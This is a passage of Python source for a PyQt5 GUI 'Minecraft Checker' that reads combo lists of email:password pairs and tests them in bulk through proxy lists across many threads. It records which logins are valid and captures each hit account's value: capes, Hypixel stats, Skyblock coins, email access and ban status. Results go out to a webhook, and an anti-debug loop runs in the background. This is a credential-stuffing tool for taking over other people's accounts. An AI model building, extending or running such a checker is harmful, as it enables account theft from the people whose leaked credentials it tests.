        filter_layout.addWidget(self.filter_combo)
        self.filter_combo.currentIndexChanged.connect(self.filter_results)
        
        filter_layout.addSpacing(20)
        filter_layout.addWidget(QLabel("Search:"))
        self.search_input = QLineEdit()
        self.search_input.setPlaceholderText("Search email / username...")
        self.search_input.textChanged.connect(self.filter_results)
        filter_layout.addWidget(self.search_input)
        
        filter_layout.addStretch()
        
        # Action buttons
        clear_btn = QPushButton("Clear Table")
        clear_btn.clicked.connect(self.clear_results_table)
        copy_btn = QPushButton("Copy Selected")
        copy_btn.clicked.connect(self.copy_selected_results)
        export_btn = QPushButton("Export Results")
        export_btn.clicked.connect(self.export_results_table)
        
        filter_layout.addWidget(clear_btn)
        filter_layout.addWidget(copy_btn)
        filter_layout.addWidget(export_btn)
        
        layout.addWidget(filter_widget)
        
        # Results table - Minecraft specific columns
        self.results_table = QTableWidget()
        self.results_table.setColumnCount(15)
        self.results_table.setHorizontalHeaderLabels([
            "ID", "Email", "Password", "Status", "Username", 
            "Account Type", "Hypixel Name", "Hypixel Level", "Capes",
            "Email Access", "Skyblock Coins", "Bedwars Stars", "Banned", "Donut SMP", "Details"
        ])
        self.results_table.setSelectionBehavior(QTableWidget.SelectRows)
        self.results_table.setAlternatingRowColors(True)
        self.results_table.setSortingEnabled(True)
        self.results_table.horizontalHeader().setStretchLastSection(True)
        self.results_table.setColumnWidth(0, 50)  # ID
        self.results_table.setColumnWidth(1, 180)  # Email
        self.results_table.setColumnWidth(2, 120)  # Password
        self.results_table.setColumnWidth(3, 80)   # Status
        self.results_table.setColumnWidth(4, 120)  # Username
        self.results_table.setColumnWidth(5, 150)  # Account Type
        self.results_table.setColumnWidth(6, 120)  # Hypixel Name
        self.results_table.setColumnWidth(7, 100)  # Hypixel Level
        self.results_table.setColumnWidth(8, 100)  # Capes
        self.results_table.setColumnWidth(9, 100)  # Email Access
        self.results_table.setColumnWidth(10, 120)  # Skyblock Coins
        self.results_table.setColumnWidth(11, 100)  # Bedwars Stars
        self.results_table.setColumnWidth(12, 80)   # Banned
        self.results_table.setColumnWidth(13, 110)  # Donut SMP
        
        self.configure_table(self.results_table, row_height=36)
        layout.addWidget(self.results_table)
        
        # Status label
        self.results_status_label = QLabel("No results yet")
        self.results_status_label.setStyleSheet("color: #9ca3af; padding: 5px;")
        layout.addWidget(self.results_status_label)
        
        return widget
        
    def select_combo_file(self):
        # .exe compatible file dialog
        base_dir = get_base_dir()
        
        file_path, _ = QFileDialog.getOpenFileName(
            self, "Select Combo File", 
            base_dir,
            "Text Files (*.txt);;All Files (*)"
        )
        if file_path:
            self.combo_file_path = file_path
            file_name = os.path.basename(file_path)
            # Truncate long filenames
            if len(file_name) > 40:
                file_name = file_name[:37] + "..."
            self.combo_file_label.setText(file_name)
            self.combo_file_label.setStyleSheet("color: #10b981; font-size: 11px; padding: 5px;")
            
            # Load combos into mini table
            self.load_combos_to_table(file_path)
    
    def load_combos_to_table(self, file_path):
        """Load combos from file into the bulk mini table - optimized for large files"""
        try:
            self.bulk_mini_table.setRowCount(0)
            self.bulk_combo_data.clear()
            
            # Disable sorting and updates for performance
            self.bulk_mini_table.setSortingEnabled(False)
            self.bulk_mini_table.setUpdatesEnabled(False)
            
            try:
                # Read file in chunks to avoid memory issues
                combos = []
                with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
                    for line in f:
                        line = line.strip()
                        if line and ':' in line:
                            combos.append(line)
                
                # Remove duplicates
                combos = list(set(combos))
                
                # Limit to first 200 for display (to avoid performance issues)
                display_limit = min(200, len(combos))
                
                # Batch insert rows for better performance
                self.bulk_mini_table.setRowCount(display_limit)
                
                for i, combo in enumerate(combos[:display_limit]):
                    parts = combo.split(':', 1)
                    if len(parts) == 2:
                        email, password = parts[0].strip(), parts[1].strip()
                        if email and password:
                            # Store in combo data
                            key = f"{email}:{password}"
                            self.bulk_combo_data[key] = {
                                'email': email,
                                'password': password,
                                'status': 'Not Checked',
                                'username': 'N/A',
                                'account_type': 'N/A',
                                'details': 'Waiting to check...'
                            }
                            
                            # Add to table
                            self.bulk_mini_table.setItem(i, 0, QTableWidgetItem(str(i + 1)))  # ID
                            self.bulk_mini_table.setItem(i, 1, QTableWidgetItem(email))
                            self.bulk_mini_table.setItem(i, 2, QTableWidgetItem(password))
                            
                            status_item = QTableWidgetItem("Not Checked")
                            status_item.setForeground(QColor("#9ca3af"))
                            self.bulk_mini_table.setItem(i, 3, status_item)
                            
                            self.bulk_mini_table.setItem(i, 4, QTableWidgetItem("N/A"))  # Username
                            self.bulk_mini_table.setItem(i, 5, QTableWidgetItem("N/A"))  # Account Type
                            self.bulk_mini_table.setItem(i, 6, QTableWidgetItem("N/A"))  # Hypixel Name
                            self.bulk_mini_table.setItem(i, 7, QTableWidgetItem("N/A"))  # Hypixel Level
                            self.bulk_mini_table.setItem(i, 8, QTableWidgetItem("N/A"))  # Capes
                            self.bulk_mini_table.setItem(i, 9, QTableWidgetItem("N/A"))  # Email Access
                            self.bulk_mini_table.setItem(i, 10, QTableWidgetItem("N/A"))  # Skyblock Coins
                            self.bulk_mini_table.setItem(i, 11, QTableWidgetItem("N/A"))  # Bedwars Stars
                            self.bulk_mini_table.setItem(i, 12, QTableWidgetItem("Unknown"))  # Banned
                            self.bulk_mini_table.setItem(i, 13, QTableWidgetItem("N/A"))  # Donut SMP
                            self.bulk_mini_table.setItem(i, 14, QTableWidgetItem("Waiting to check..."))  # Details
                
                if len(combos) > display_limit:
                    info_row = self.bulk_mini_table.rowCount()
                    self.bulk_mini_table.insertRow(info_row)
                    info_item = QTableWidgetItem(f"... and {len(combos) - display_limit} more combos (showing first {display_limit})")
                    info_item.setForeground(QColor("#9ca3af"))
                    self.bulk_mini_table.setItem(info_row, 0, info_item)
                    self.bulk_mini_table.setSpan(info_row, 0, 15, 1)
                
            finally:
                # Re-enable updates
                self.bulk_mini_table.setUpdatesEnabled(True)
                self.bulk_mini_table.setSortingEnabled(True)
                
        except Exception as e:
            print(f"Error loading combos to table: {e}")
            QMessageBox.warning(self, "Error", f"Failed to load combos: {str(e)}")
            
    def select_proxy_file(self):
        # .exe compatible file dialog
        base_dir = get_base_dir()
        
        file_path, _ = QFileDialog.getOpenFileName(
            self, "Select Proxy File",
            base_dir,
            "Text Files (*.txt);;All Files (*)"
        )
        if file_path:
            self.proxy_file_path = file_path
            file_name = os.path.basename(file_path)
            # Truncate long filenames
            if len(file_name) > 40:
                file_name = file_name[:37] + "..."
            self.proxy_file_label.setText(file_name)
            self.proxy_file_label.setStyleSheet("color: #10b981; font-size: 11px; padding: 5px;")
            
    def start_bulk_check(self):
        if not hasattr(self, 'combo_file_path'):
            QMessageBox.warning(self, "Error", "Please select a combo file")
            return
            
        proxy_type_map = {"None": "4", "HTTP/S": "1", "SOCKS4": "2", "SOCKS5": "3"}
        proxy_type = proxy_type_map[self.proxy_type_combo.currentText()]
        threads = self.threads_spin.value()
        proxy_path = getattr(self, 'proxy_file_path', None)
        
        success, message = start_bulk_check(self.combo_file_path, proxy_path, proxy_type, threads)
        if success:
            # Clear previous results
            self.results_table.setRowCount(0)
            # Auto-switch to Results tab
            if self.main_tabs:
                self.main_tabs.setCurrentIndex(3)  # Results tab is index 3
            self.start_btn.setEnabled(False)
            self.start_btn.setText("Checking...")
            QMessageBox.information(self, "Success", message)
        else:
            QMessageBox.warning(self, "Error", message)
            
    def check_single(self):
        email = self.single_email.text()
        password = self.single_password.text()
        if not email or not password:
            QMessageBox.warning(self, "Error", "Please enter both email and password")
            return
        
        # Add to mini table
        self.single_mini_table.setRowCount(0)
        self.single_combo_data.clear()
        
        key = f"{email}:{password}"
        self.single_combo_data[key] = {
            'email': email,
            'password': password,
            'status': 'Checking...',
            'username': 'N/A',
            'account_type': 'N/A',
            'details': 'Checking account...'
        }
        
        row = self.single_mini_table.rowCount()
        self.single_mini_table.insertRow(row)
        self.single_mini_table.setItem(row, 0, QTableWidgetItem("1"))  # ID
        self.single_mini_table.setItem(row, 1, QTableWidgetItem(email))
        self.single_mini_table.setItem(row, 2, QTableWidgetItem(password))
        
        status_item = QTableWidgetItem("Checking...")
        status_item.setForeground(QColor("#fbbf24"))
        self.single_mini_table.setItem(row, 3, status_item)
        self.single_mini_table.setItem(row, 4, QTableWidgetItem("N/A"))  # Username
        self.single_mini_table.setItem(row, 5, QTableWidgetItem("N/A"))  # Account Type
        self.single_mini_table.setItem(row, 6, QTableWidgetItem("N/A"))  # Hypixel Name
        self.single_mini_table.setItem(row, 7, QTableWidgetItem("N/A"))  # Hypixel Level
        self.single_mini_table.setItem(row, 8, QTableWidgetItem("N/A"))  # Capes
        self.single_mini_table.setItem(row, 9, QTableWidgetItem("N/A"))  # Email Access
        self.single_mini_table.setItem(row, 10, QTableWidgetItem("N/A"))  # Skyblock Coins
        self.single_mini_table.setItem(row, 11, QTableWidgetItem("N/A"))  # Bedwars Stars
        self.single_mini_table.setItem(row, 12, QTableWidgetItem("Unknown"))  # Banned
        self.single_mini_table.setItem(row, 13, QTableWidgetItem("N/A"))  # Donut SMP
        self.single_mini_table.setItem(row, 14, QTableWidgetItem("Checking account..."))  # Details
        
        try:
            status, result_text = check_single_account(email, password)
            
            # Find the row - it should be row 0 since we just added it
            row = 0
            if self.single_mini_table.rowCount() > 0:
                # Verify it's the right row by checking email
                for r in range(self.single_mini_table.rowCount()):
                    email_item = self.single_mini_table.item(r, 1)
                    if email_item and email_item.text() == email:
                        row = r
                        break
            
            # Update mini table with result
            if key in self.single_combo_data:
                if status == "valid":
                    self.single_combo_data[key]['status'] = 'VALID'
                    status_item = QTableWidgetItem("VALID")
                    status_item.setForeground(QColor("#10b981"))
                    self.single_mini_table.setItem(row, 3, status_item)
                    
                    # Try to get details from results
                    try:
                        with open(f"results/single_check/Capture.txt", 'r', encoding='utf-8') as f:
                            content = f.read()
                            if email in content:
                                # Extract username if available
                                import re
                                name_match = re.search(r'Name: (.+)', content)
                                if name_match:
                                    self.single_combo_data[key]['username'] = name_match.group(1)
                                    self.single_mini_table.setItem(row, 4, QTableWidgetItem(name_match.group(1)))
                                
                                type_match = re.search(r'Account Type: (.+)', content)
                                if type_match:
                                    self.single_combo_data[key]['account_type'] = type_match.group(1)
                                    self.single_mini_table.setItem(row, 5, QTableWidgetItem(type_match.group(1)))
                                
                                # Try to extract other fields from results
                                hypixl_match = re.search(r'Hypixel Name: (.+)', content)
                                if hypixl_match:
                                    self.single_mini_table.setItem(row, 6, QTableWidgetItem(hypixl_match.group(1)))
                                
                                level_match = re.search(r'Hypixel Level: (\d+)', content)
                                if level_match:
                                    self.single_mini_table.setItem(row, 7, QTableWidgetItem(level_match.group(1)))
                                
                                capes_match = re.search(r'Capes: (.+)', content)
                                if capes_match:
                                    self.single_mini_table.setItem(row, 8, QTableWidgetItem(capes_match.group(1)))
                                
                                access_match = re.search(r'Email Access: (.+)', content)
                                if access_match:
                                    self.single_mini_table.setItem(row, 9, QTableWidgetItem(access_match.group(1)))
                                
                                self.single_combo_data[key]['details'] = "Account is valid"
                                self.single_mini_table.setItem(row, 14, QTableWidgetItem("Account is valid"))
                    except Exception as e:
                        print(f"Error reading capture file: {e}")
                        self.single_combo_data[key]['details'] = "Account is valid"
                        self.single_mini_table.setItem(row, 14, QTableWidgetItem("Account is valid"))
                else:
                    # Invalid account
                    self.single_combo_data[key]['status'] = 'INVALID'
                    status_item = QTableWidgetItem("INVALID")
                    status_item.setForeground(QColor("#ef4444"))
                    self.single_mini_table.setItem(row, 3, status_item)
                    
                    # Update details with error message
                    details_text = result_text[:100] if result_text and len(result_text) > 100 else (result_text if result_text else "Invalid account")
                    self.single_combo_data[key]['details'] = details_text
                    self.single_mini_table.setItem(row, 14, QTableWidgetItem(details_text))
        except Exception as e:
            print(f"Error updating single check result: {e}")
            # Still try to update status to show error
            try:
                row = 0
                if self.single_mini_table.rowCount() > 0:
                    for r in range(self.single_mini_table.rowCount()):
                        email_item = self.single_mini_table.item(r, 1)
                        if email_item and email_item.text() == email:
                            row = r
                            break
                status_item = QTableWidgetItem("ERROR")
                status_item.setForeground(QColor("#ef4444"))
                self.single_mini_table.setItem(row, 3, status_item)
                self.single_mini_table.setItem(row, 14, QTableWidgetItem(f"Error: {str(e)[:50]}"))
            except:
                pass
        
    def test_webhook(self):
        success, message = test_webhook_func()
        if success:
            QMessageBox.information(self, "Success", message)
        else:
            QMessageBox.warning(self, "Error", message)
            
    def save_webhook(self):
        webhook_url = self.webhook_url.text()
        success, message = save_webhook_func(webhook_url)
        if success:
            QMessageBox.information(self, "Success", message)
        else:
            QMessageBox.warning(self, "Error", message)
            
    def save_settings(self):
        """Save all settings to config.json"""
        try:
            json_config = load_json_config()
            
            # Save webhook settings
            json_config['Settings']['Webhook'] = self.webhook_url.text()
            json_config['Settings']['Embed'] = 'True' if self.use_embed.isChecked() else 'False'
            json_config['Settings']['Ping Everyone'] = 'True' if self.ping_everyone.isChecked() else 'False'
            
            # Save capture settings
            capture_map = {
                'hypixelname': 'Hypixel Name',
                'hypixellevel': 'Hypixel Level',
                'hypixelfirstlogin': 'First Hypixel Login',
                'hypixellastlogin': 'Last Hypixel Login',
                'optifinecape': 'Optifine Cape',
                'mcapes': 'Minecraft Capes',
                'access': 'Working Hotmail',
                'hypixelsbcoins': 'Hypixel Skyblock Coins',
                'hypixelbwstars': 'Hypixel Bedwars Stars',
                'namechange': 'Name Change Availability',
                'donutcheck': 'Donut Check'
            }
            
            for key, config_key in capture_map.items():
                if key in self.capture_boxes:
                    json_config['Captures'][config_key] = 'True' if self.capture_boxes[key].isChecked() else 'False'
            
            save_json_config(json_config)
            loadconfig()  # Reload config into memory
            QMessageBox.information(self, "Success", "Settings saved successfully!")
        except Exception as e:
            QMessageBox.warning(self, "Error", f"Failed to save settings: {str(e)}")
            
    def load_settings(self):
        """Load settings from config.json into UI"""
        try:
            json_config = load_json_config()
            
            # Load webhook settings
            self.webhook_url.setText(json_config['Settings'].get('Webhook', ''))
            self.use_embed.setChecked(json_config['Settings'].get('Embed', 'False') == 'True')
            self.ping_everyone.setChecked(json_config['Settings'].get('Ping Everyone', 'False') == 'True')
            
            # Load capture settings
            capture_map = {
                'hypixelname': 'Hypixel Name',
                'hypixellevel': 'Hypixel Level',
                'hypixelfirstlogin': 'First Hypixel Login',
                'hypixellastlogin': 'Last Hypixel Login',
                'optifinecape': 'Optifine Cape',
                'mcapes': 'Minecraft Capes',
                'access': 'Working Hotmail',
                'hypixelsbcoins': 'Hypixel Skyblock Coins',
                'hypixelbwstars': 'Hypixel Bedwars Stars',
                'namechange': 'Name Change Availability',
                'donutcheck': 'Donut Check'
            }
            
            for key, config_key in capture_map.items():
                if key in self.capture_boxes:
                    value = json_config['Captures'].get(config_key, 'False')
                    self.capture_boxes[key].setChecked(value == 'True')
        except Exception as e:
            print(f"Error loading settings: {e}")
    
    def update_results_table(self):
        """Update results table with new results from results_list"""
        try:
            # Get new results quickly while holding lock
            with results_lock:
                current_row_count = self.results_table.rowCount()
                new_results = results_list[current_row_count:]
            
            # Process results outside the lock to avoid blocking other threads
            if new_results:
                for result in new_results:
                    try:
                        if not result or not hasattr(result, 'email'):
                            continue
                            
                        row = self.results_table.rowCount()
                        self.results_table.insertRow(row)
                        
                        # ID
                        self.results_table.setItem(row, 0, QTableWidgetItem(str(row + 1)))
                        
                        # Email
                        email_text = str(result.email) if result.email else "Unknown"
                        self.results_table.setItem(row, 1, QTableWidgetItem(email_text))
                        
                        # Password
                        password_text = str(result.password) if result.password else ""
                        self.results_table.setItem(row, 2, QTableWidgetItem(password_text))
                        
                        # Status (Valid or Invalid)
                        is_invalid = isinstance(result, InvalidAccount)
                        if is_invalid:
                            status_text = getattr(result, 'reason', 'INVALID')
                            if len(status_text) > 50:
                                status_text = status_text[:50]
                            status_item = QTableWidgetItem(status_text)
                            status_item.setForeground(QColor("#ef4444"))  # Red for invalid
                        else:
                            status_item = QTableWidgetItem("VALID")
                            status_item.setForeground(QColor("#10b981"))  # Green for valid
                        self.results_table.setItem(row, 3, status_item)
                        
                        # Username
                        username_text = str(result.name) if hasattr(result, 'name') and result.name else "N/A"
                        self.results_table.setItem(row, 4, QTableWidgetItem(username_text))
                        
                        # Account Type
                        type_text = str(result.type) if hasattr(result, 'type') and result.type else "N/A"
                        self.results_table.setItem(row, 5, QTableWidgetItem(type_text))
                        
                        # Hypixel Name
                        hypixl_text = str(result.hypixl) if hasattr(result, 'hypixl') and result.hypixl else "N/A"
                        self.results_table.setItem(row, 6, QTableWidgetItem(hypixl_text))
                        
                        # Hypixel Level
                        level_text = str(result.level) if hasattr(result, 'level') and result.level else "N/A"
                        self.results_table.setItem(row, 7, QTableWidgetItem(level_text))
                        
                        # Capes
                        capes_text = "N/A"
                        if hasattr(result, 'capes') and result.capes:
                            capes_text = str(result.capes)
                        elif hasattr(result, 'cape') and result.cape:
                            capes_text = str(result.cape)
                        self.results_table.setItem(row, 8, QTableWidgetItem(capes_text))
                        
                        # Email Access
                        access_text = str(result.access) if hasattr(result, 'access') and result.access else "N/A"
                        self.results_table.setItem(row, 9, QTableWidgetItem(access_text))
                        
                        # Skyblock Coins
                        sbcoins_text = str(result.sbcoins) if hasattr(result, 'sbcoins') and result.sbcoins else "N/A"
                        self.results_table.setItem(row, 10, QTableWidgetItem(sbcoins_text))
                        
                        # Bedwars Stars
                        bwstars_text = str(result.bwstars) if hasattr(result, 'bwstars') and result.bwstars else "N/A"
                        self.results_table.setItem(row, 11, QTableWidgetItem(bwstars_text))
                        
                        # Banned
                        banned_text = "Unknown"
                        if hasattr(result, 'banned') and result.banned:
                            banned_text = str(result.banned)
                        banned_item = QTableWidgetItem(banned_text)
                        if banned_text and banned_text != "Unknown":
                            banned_item.setForeground(QColor("#ef4444"))
                        self.results_table.setItem(row, 12, banned_item)
                        
                        # Donut SMP status
                        donut_text = "N/A"
                        if hasattr(result, 'donut_status') and result.donut_status:
                            donut_text = str(result.donut_status).title()
                        donut_item = QTableWidgetItem(donut_text)
                        if donut_text.lower() == "banned":
                            donut_item.setForeground(QColor("#ef4444"))
                        elif donut_text.lower() == "unbanned":
                            donut_item.setForeground(QColor("#10b981"))
                        self.results_table.setItem(row, 13, donut_item)
                        
                        # Details (summary)
                        if is_invalid:
                            details = status_text
                        else:
                            details = f"Type: {type_text}"
                            if hypixl_text != "N/A":
                                details += f" | Hypixel: {hypixl_text}"
                            if level_text != "N/A":
                                details += f" | Level: {level_text}"
                            if donut_text != "N/A":
                                details += f" | Donut: {donut_text}"
                        self.results_table.setItem(row, 14, QTableWidgetItem(details))
                        
                        # Scroll to bottom to show latest result
                        self.results_table.scrollToBottom()
                    except Exception as e:
                        print(f"Error adding result to table: {e}")
                        continue
                
                # Update status label
                try:
                    with results_lock:
                        total_results = len(results_list)
                    if total_results > 0:
                        self.results_status_label.setText(f"Showing {total_results} result(s)")
                    else:
                        self.results_status_label.setText("No results yet")
                except Exception:
                    pass
                    
        except Exception as e:
            print(f"Error updating results table: {e}")
    
    def filter_results(self):
        """Filter results table based on filter combo and search input"""
        filter_text = self.filter_combo.currentText().lower()
        search_text = self.search_input.text().lower()
        
        for row in range(self.results_table.rowCount()):
            should_show = True
            
            # Apply filter
            if filter_text != "all":
                status_item = self.results_table.item(row, 3)
                if status_item:
                    status = status_item.text().lower()
                    if filter_text == "valid" and status != "valid":
                        should_show = False
                    elif filter_text == "invalid" and status == "valid":
                        should_show = False
                    elif filter_text == "nfa" and "nfa" not in status:
                        should_show = False
                    elif filter_text == "xbox game pass":
                        account_type_item = self.results_table.item(row, 6)
                        if account_type_item and "xbox" not in account_type_item.text().lower():
                            should_show = False
            
            # Apply search
            if should_show and search_text:
                found = False
                for col in range(self.results_table.columnCount()):
                    item = self.results_table.item(row, col)
                    if item and search_text in item.text().lower():
                        found = True
                        break
                should_show = found
            
            self.results_table.setRowHidden(row, not should_show)
    
    def clear_results_table(self):
        """Clear all results from the table"""
        reply = QMessageBox.question(self, "Clear Results", "Are you sure you want to clear all results?",
                                     QMessageBox.Yes | QMessageBox.No, QMessageBox.No)
        if reply == QMessageBox.Yes:
            self.results_table.setRowCount(0)
            with results_lock:
                results_list.clear()
            self.results_status_label.setText("No results yet")
    
    def copy_selected_results(self):
        """Copy selected rows to clipboard"""
        selected_rows = set()
        for item in self.results_table.selectedItems():
            selected_rows.add(item.row())
        
        if not selected_rows:
            QMessageBox.information(self, "Info", "No rows selected")
            return
        
        clipboard_text = []
        for row in sorted(selected_rows):
            row_data = []
            for col in range(self.results_table.columnCount()):
                item = self.results_table.item(row, col)
                row_data.append(item.text() if item else "")
            clipboard_text.append("\t".join(row_data))
        
        clipboard = QApplication.clipboard()
        clipboard.setText("\n".join(clipboard_text))
        QMessageBox.information(self, "Success", f"Copied {len(selected_rows)} row(s) to clipboard")
    
    def export_results_table(self):
        """Export results table to CSV file"""
        if self.results_table.rowCount() == 0:
            QMessageBox.information(self, "Info", "No results to export")
            return
        
        # Get save path - .exe compatible
        base_dir = get_base_dir()
        
        file_path, _ = QFileDialog.getSaveFileName(
            self, "Export Results", 
            os.path.join(base_dir, "results_export.csv"),
            "CSV Files (*.csv)"
        )
        
        if file_path:
            try:
                with open(file_path, 'w', encoding='utf-8') as f:
                    # Write headers
                    headers = []
                    for col in range(self.results_table.columnCount()):
                        headers.append(self.results_table.horizontalHeaderItem(col).text())
                    f.write(",".join(headers) + "\n")
                    
                    # Write data
                    for row in range(self.results_table.rowCount()):
                        row_data = []
                        for col in range(self.results_table.columnCount()):
                            item = self.results_table.item(row, col)
                            text = item.text() if item else ""
                            # Escape commas and quotes
                            text = text.replace('"', '""')
                            if ',' in text or '"' in text:
                                text = f'"{text}"'
                            row_data.append(text)
                        f.write(",".join(row_data) + "\n")
                
                QMessageBox.information(self, "Success", f"Results exported to {file_path}")
            except Exception as e:
                QMessageBox.warning(self, "Error", f"Failed to export: {str(e)}")
        
    def update_stats(self):
        stats = get_stats_dict()
        self.stat_labels["Checked"].setText(str(stats["checked"]))
        self.stat_labels["Hits"].setText(str(stats["hits"]))
        self.stat_labels["Bad"].setText(str(stats["bad"]))
        self.stat_labels["NFA"].setText(str(stats["sfa"] + stats["mfa"]))
        self.stat_labels["CPM"].setText(str(stats["cpm"]))
        
        # Calculate and update hitrate
        if stats["checked"] > 0:
            hitrate = (stats["hits"] / stats["checked"]) * 100
            self.avg_hitrate_label.setText(f"{hitrate:.2f}%")
        else:
            self.avg_hitrate_label.setText("0.00%")
        
        # Calculate and update capes hitrate
        if stats["hits"] > 0:
            # Count accounts with capes from results_list
            capes_count = 0
            try:
                with results_lock:
                    for result in results_list:
                        if result.capes and result.capes != "N/A" and result.capes.strip():
                            capes_count += 1
            except:
                pass
            
            capes_hitrate = (capes_count / stats["hits"]) * 100
            self.avg_capes_hitrate_label.setText(f"{capes_hitrate:.2f}%")
        else:
            self.avg_capes_hitrate_label.setText("0.00%")
        
        # Update top bar stats
        if hasattr(self, 'top_stats'):
            self.top_stats["Total"].setText(str(stats.get("total", 0)))
            self.top_stats["Checked"].setText(str(stats["checked"]))
            self.top_stats["Valid"].setText(str(stats["hits"]))
            self.top_stats["Invalid"].setText(str(stats["bad"]))
            
        # Update progress bar
        if stats.get("total", 0) > 0:
            progress = int((stats["checked"] / stats["total"]) * 100)
            self.progress_bar.setValue(progress)
            self.progress_bar.setFormat(f"{progress}% ({stats['checked']}/{stats['total']})")
        else:
            self.progress_bar.setValue(0)
            self.progress_bar.setFormat("0%")
        
        # Update CPM
        if hasattr(self, 'cpm_label'):
            self.cpm_label.setText(f"CPM: {stats['cpm']}")
        
        # Re-enable start button if checking is done
        if hasattr(self, 'start_btn') and not stats.get("is_checking", False):
            self.start_btn.setEnabled(True)
            self.start_btn.setText("Start Checking")
        
        # Update tables on the next cycle to keep UI responsive on Windows
        QTimer.singleShot(0, self.update_results_table)
        QTimer.singleShot(0, self.update_bulk_mini_table)
        QTimer.singleShot(0, self.update_single_mini_table)
    
    def update_bulk_mini_table(self):
        """Update bulk mini table with results from results_list - same content as large table"""
        try:
            with results_lock:
                for result in results_list:
                    try:
                        key = f"{result.email}:{result.password}"
                        
                        # Find row in table (check email column which is now column 1)
                        found_row = None
                        for row in range(self.bulk_mini_table.rowCount()):
                            try:
                                email_item = self.bulk_mini_table.item(row, 1)
                                if email_item and email_item.text() == result.email:
                                    found_row = row
                                    break
                            except Exception:
                                continue
                        
                        if found_row is not None:
                            # Check if result is invalid
                            is_invalid = isinstance(result, InvalidAccount)
                            
                            if is_invalid:
                                # Update status to INVALID (column 3)
                                status_text = getattr(result, 'reason', 'INVALID')
                                status_item = QTableWidgetItem(status_text)
                                status_item.setForeground(QColor("#ef4444"))  # Red for invalid
                                self.bulk_mini_table.setItem(found_row, 3, status_item)
                                
                                # Donut status defaults to N/A for invalid entries
                                self.bulk_mini_table.setItem(found_row, 13, QTableWidgetItem("N/A"))
                                
                                # Update details (column 14) with invalid reason
                                details_text = status_text[:100] if len(status_text) > 100 else status_text
                                self.bulk_mini_table.setItem(found_row, 14, QTableWidgetItem(details_text))
                                
                                # Update combo data
                                if key in self.bulk_combo_data:
                                    self.bulk_combo_data[key]['status'] = 'INVALID'
                                    self.bulk_combo_data[key]['details'] = details_text
                            else:
                                # Update status (column 3) - VALID account
                                status_item = QTableWidgetItem("VALID")
                                status_item.setForeground(QColor("#10b981"))
                                self.bulk_mini_table.setItem(found_row, 3, status_item)
                                
                                # Update username (column 4)
                                if result.name:
                                    self.bulk_mini_table.setItem(found_row, 4, QTableWidgetItem(result.name))
                                
                                # Update account type (column 5)
                                if result.type:
                                    self.bulk_mini_table.setItem(found_row, 5, QTableWidgetItem(result.type))
                                
                                # Update Hypixel Name (column 6)
                                if result.hypixl:
                                    self.bulk_mini_table.setItem(found_row, 6, QTableWidgetItem(result.hypixl))
                                
                                # Update Hypixel Level (column 7)
                                if result.level:
                                    self.bulk_mini_table.setItem(found_row, 7, QTableWidgetItem(str(result.level)))
                                
                                # Update Capes (column 8)
                                capes_text = result.capes or (result.cape or "N/A")
                                self.bulk_mini_table.setItem(found_row, 8, QTableWidgetItem(capes_text))
                                
                                # Update Email Access (column 9)
                                if result.access:
                                    self.bulk_mini_table.setItem(found_row, 9, QTableWidgetItem(result.access))
                                
                                # Update Skyblock Coins (column 10)
                                if result.sbcoins:
                                    self.bulk_mini_table.setItem(found_row, 10, QTableWidgetItem(str(result.sbcoins)))
                                
                                # Update Bedwars Stars (column 11)
                                if result.bwstars:
                                    self.bulk_mini_table.setItem(found_row, 11, QTableWidgetItem(str(result.bwstars)))
                                
                                # Update Banned (column 12)
                                banned_text = str(result.banned) if result.banned else "Unknown"
                                banned_item = QTableWidgetItem(banned_text)
                                if result.banned and result.banned != "Unknown":
                                    banned_item.setForeground(QColor("#ef4444"))
                                self.bulk_mini_table.setItem(found_row, 12, banned_item)
                                
                                # Update Donut SMP status (column 13)
                                donut_text = "N/A"
                                if getattr(result, 'donut_status', None):
                                    donut_text = str(result.donut_status).title()
                                donut_item = QTableWidgetItem(donut_text)
                                if donut_text.lower() == "banned":
                                    donut_item.setForeground(QColor("#ef4444"))
                                elif donut_text.lower() == "unbanned":
                                    donut_item.setForeground(QColor("#10b981"))
                                self.bulk_mini_table.setItem(found_row, 13, donut_item)
                                
                                # Update details (column 14)
                                details = f"Type: {result.type}"
                                if result.hypixl:
                                    details += f" | Hypixel: {result.hypixl}"
                                if result.level:
                                    details += f" | Level: {result.level}"
                                if getattr(result, 'donut_status', None):
                                    details += f" | Donut: {result.donut_status}"
                                self.bulk_mini_table.setItem(found_row, 14, QTableWidgetItem(details))
                                
                                # Update combo data
                                if key in self.bulk_combo_data:
                                    self.bulk_combo_data[key]['status'] = 'VALID'
                                    self.bulk_combo_data[key]['username'] = result.name or 'N/A'
                                    self.bulk_combo_data[key]['account_type'] = result.type or 'N/A'
                                    self.bulk_combo_data[key]['details'] = details
                    except Exception as e:
                        print(f"Error processing result in bulk mini table: {e}")
                        continue
        except Exception as e:
            print(f"Error updating bulk mini table: {e}")
    
    def update_single_mini_table(self):
        """Update single mini table - already handled in check_single"""
        pass  # Single check updates are handled in check_single method

def continuous_anti_debug():
    """Run anti-debug checks continuously in background"""
    while True:
        try:
            time.sleep(5)  # Check every 5 seconds
            anti_debug_protection()
        except:
            pass

if __name__ == "__main__":
    # Force output to be visible on Windows
    if os.name == 'nt':
        import sys
        # Ensure stdout and stderr are not buffered (Python 3.7+)
        try:
            sys.stdout.reconfigure(encoding='utf-8', errors='replace')
            sys.stderr.reconfigure(encoding='utf-8', errors='replace')
        except AttributeError:
            # Python < 3.7 - use setvbuf equivalent
            import io
            sys.stdout = io.TextIOWrapper(sys.stdout.buffer, encoding='utf-8', errors='replace', line_buffering=True)
            sys.stderr = io.TextIOWrapper(sys.stderr.buffer, encoding='utf-8', errors='replace', line_buffering=True)
        # Print startup message
        print("Starting Minecraft Checker...")
        sys.stdout.flush()
    
    # Check if imports were successful
    if not IMPORTS_SUCCESSFUL:
        print("="*60)
        print("[FATAL ERROR] Failed to import required modules")
        print("="*60)
        print(f"Import Error: {IMPORT_ERROR}")
        print("\nPlease install all required dependencies:")
        print("  pip install PyQt5 requests PySocks colorama urllib3 Pillow")
        print("  pip install git+https://github.com/ammaraskar/pyCraft.git")
        print("\nFull error details:")
        traceback.print_exc()
        print("="*60)
        print("Press Enter to exit...")
        try:
            input()
        except:
            if os.name == 'nt':
                os.system('pause')
        sys.exit(1)
    
    try:
        # Generate config.json immediately on startup
        ensure_config_exists()
        
        # Create Results folder structure on startup using absolute paths
        try:
            results_dir = get_results_dir()
            
            # Create main results directory
            if not os.path.exists(results_dir):
                os.makedirs(results_dir, exist_ok=True)
                print(f"[INFO] Created results directory: {results_dir}")
            
            # Create Capes subdirectory
